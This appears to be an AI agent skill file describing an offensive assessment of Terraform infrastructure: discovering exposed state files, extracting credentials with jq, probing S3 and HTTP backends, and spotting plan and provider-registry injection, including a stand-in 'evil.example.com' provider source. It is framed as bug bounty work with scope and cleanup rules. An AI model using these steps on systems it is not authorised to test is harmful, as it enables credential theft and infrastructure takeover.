---
name: terraform-state-abuse
description: Terraform abuse: state secrets, backend misconfig, plan injection
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, cloud]
tags: [terraform, iac, state-files, cloud-sec, supply-chain, cicd]
related_skills: [dependency-supply-chain, cicd-pipeline-sec, cloud-sec]
---

# Terraform State Abuse

## When to Use

- Terraform state files are exposed: public S3/GCS/Azure blob backends, `.terraform/` directories committed to repos, or CI artifact stores.
- Assessing IaC pipelines for secrets leakage, missing state locking, or backend misconfiguration.
- Evaluating risks from untrusted plan files or attacker-controlled provider sources.
- Bug bounty targets with exposed infrastructure-as-code or CI runners.

## Procedure

### 1. Discover state files

- Public backends: enumerate S3 buckets (`s3://<acct>-terraform-state`, common prefixes `env/`, `terraform/state/`), GCS buckets (`*.terraform-state`), Azure blob containers.
- Repos: `find . -name "terraform.tfstate*" -o -name ".terraform" | head`; check `.gitignore` gaps and git history (`git log --all --full-history -- "*tfstate*"`).
- CI: GitHub Actions artifacts (`gh api repos/{org}/{repo}/actions/artifacts`), runner workdirs, cache buckets shared across pipelines.
- *Check:* record exact URL/bucket/path and access method that exposed the file.

### 2. Parse state for secrets

- `terraform show -json terraform.tfstate > state.json` (or `jq . state.json` directly on raw tfstate).
- Hunt: `jq -r '.. | objects | keys[]' state.json | sort -u` then grep keys like `password`, `token`, `secret`, `private_key`, `connection_string`, `kube_config`.
- Common hits: DB master passwords in `aws_db_instance`, cloud API tokens in providers' `sensitive_attributes`, SSH private keys in `tls_private_key`/provisioner attrs, `azurerm_kubernetes_cluster.kube_config_raw`.
- *Check:* verify at least one extracted credential is real (login as the target's own scope rules permit) before claiming compromise.

### 3. Probe backend misconfiguration

- S3: `aws s3api get-bucket-policy --bucket X`, check for public `Principal:"*"`, missing `aws:SourceAccount` condition, versioning/encryption off, no MFA delete.
- State locking: attempt concurrent `terraform plan` on the same backend; no DynamoDB lock table / no GCS lock = concurrent writes and state corruption window.
- HTTP backends: `curl -I http://backend/state/prod` — unauthenticated GET/PUT on state endpoints is full infra takeover.
- *Check:* capture the exact API response (policy JSON, 200 on GET) as evidence; distinguish read-only leak from write access.

### 4. Workspace / env separation failures

- Read `terraform.tfstate` in dev pipelines: does the same backend, credentials, or provider config serve prod? Look for shared `backend "s3" { key = ... }` only differing by key, with identical IAM roles.
- Check state for prod resources (`arn:...:prod`, prod hostnames) appearing in dev-labeled state.
- *Check:* demonstrate cross-env credential reachability (e.g., dev-role token lists prod resources) without modifying anything.

### 5. Plan/apply injection

- Untrusted `terraform plan` files are executable data: `terraform apply stolen.plan` runs embedded provider plugins. Never apply untrusted plans — analyze with `terraform show -json plan.bin` instead.
- Provider supply chain: state/config referencing a non-official registry host (`source = "evil.example.com/namespace/type"` or `~/.terraformrc` pointing at a proxy) executes attacker code at `terraform init`.
- CI: attacker-writable PR pipelines that run `terraform plan/apply` on fork PRs, or runners persisting `.terraform/` (with cached providers + state) to shared caches.
- *Check:* for injection vectors, show the exact config/registry line and the execution trigger; do not actually run malicious providers.

## Pitfalls

- State files are versioned: even after deletion, old versions and git history still hold secrets — check bucket versioning and commit history.
- `sensitive = true` only masks CLI display, not storage: secrets are plaintext in tfstate JSON.
- `terraform show` on a hostile plan file can still be risky on old versions; prefer `terraform show -json` in an isolated container with no credentials.
- Applying any plan file executes provider binaries — treating plans as inert data is the classic mistake.
- Large state JSON: always extract keys via `jq` paths, don't dump full output.
- Shared CI caches can leak state for every workspace, not just the triggering repo.

## Verification (MANDATORY)

1. **Fresh reproduce:** from a clean session, re-run the discovery command and re-download the state file; confirm it parses and yields the reported secret paths.
2. **Negative control:** pick a properly configured backend (locked, private, least-privilege IAM) and confirm the same probing technique fails there — proves the finding is misconfiguration, not the technique.
3. **60s artifact check:** within 60 seconds, verify the artifact on disk — state JSON contains the cited `arn`/hostname/secret key names; backend misconfig evidence file contains the raw policy/HTTP response.
4. Verdict: state findings as **CONFIRMED** only with fresh evidence artifacts, or **REJECTED** if the negative control exposes the same files. Delete downloaded state files, extracted secrets, and evidence copies after recording hashes and the minimal proof needed for the report.

## Handoff

- Provider/registry and plan-file execution findings → **dependency-supply-chain**.
- CI runner, artifact, and fork-PR pipeline exposure → **cicd-pipeline-sec**.
- S3/GCS/Azure bucket policy and IAM misconfig → **cloud-sec**.
- Report writing, severity framing, appeals → **bug-bounty-reporting**.
